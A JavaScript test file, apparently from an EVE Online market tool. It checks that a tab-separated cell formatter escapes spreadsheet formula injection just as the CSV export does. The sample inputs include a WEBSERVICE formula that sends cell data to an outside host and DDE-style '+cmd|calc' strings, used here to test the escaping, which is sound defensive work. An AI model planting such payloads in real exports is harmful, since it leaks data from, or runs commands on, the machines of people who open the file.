// The tab-separated copy carries the same formula mark as the CSV export; signed amounts stay display text.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { tsvCell } from '../src/logic/tsv.js';
import { csvCell } from '../src/logic/csv.js';

test('tsvCell: a journal reason that starts like a formula is marked, as the CSV does', () => {
  const reason = '=WEBSERVICE("http://a.io/"&D5)';
  assert.equal(tsvCell(reason), `'${reason}`);
  assert.equal(tsvCell(reason), csvCell(reason).replace(/^"|"$/g, '').replace(/""/g, '"'));
});

test('tsvCell: a contract title and a structure name that start with + - @ are marked', () => {
  assert.equal(tsvCell('+cmd|calc'), "'+cmd|calc");
  assert.equal(tsvCell('-2+3+cmd'), "'-2+3+cmd");
  assert.equal(tsvCell('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(tsvCell('=1+1 Keepstar'), "'=1+1 Keepstar");
});

test('tsvCell: a formula after whitespace is marked (a spreadsheet may trim it), whatever the whitespace', () => {
  assert.equal(tsvCell('\t=1+1'), "' =1+1");
  assert.equal(tsvCell('\n@x'), "' @x");
  assert.equal(tsvCell(' =1+1'), "' =1+1");
  assert.equal(tsvCell('\u3000+cmd'), "'\u3000+cmd");
  assert.equal(tsvCell('  -2+3'), "'  -2+3");
});

test('tsvCell: the full-width forms of = + - @ are marked', () => {
  for (const c of ['＝', '＋', '－', '＠']) assert.equal(tsvCell(`${c}cmd`), `'${c}cmd`, c);
  assert.equal(tsvCell(' ＝1'), "' ＝1");
});

test('tsvCell: signed amounts and plain text are not marked', () => {
  for (const a of ['-1.2 M', '-1.2M', '+4,200', '-12,400 ISK', '-5.5 m³', '-3%', '-1,234', '-412.3 B'])
    assert.equal(tsvCell(a), a, a);
  for (const t of ['Jita 4-4', 'a=b', 'Tritanium', '', '–']) assert.equal(tsvCell(t), t);
});

test('tsvCell: a text that only starts like an amount is still marked', () => {
  assert.equal(tsvCell('-1+cmd'), "'-1+cmd");
  assert.equal(tsvCell('-1 M"&A1'), "'-1 M\"&A1");
});

test('csv and copy share the one mark: the same texts are marked by both', () => {
  for (const t of ['=1', ' =1', '\u3000@x', '＝1', '－1', 'plain', 'a=b'])
    assert.equal(tsvCell(t).startsWith("'"), csvCell(t).replace(/^"/, '').startsWith("'"), t);
});

test('tsvCell: tabs and line breaks still become one space', () => {
  assert.equal(tsvCell('a\t\tb\r\nc'), 'a b c');
});
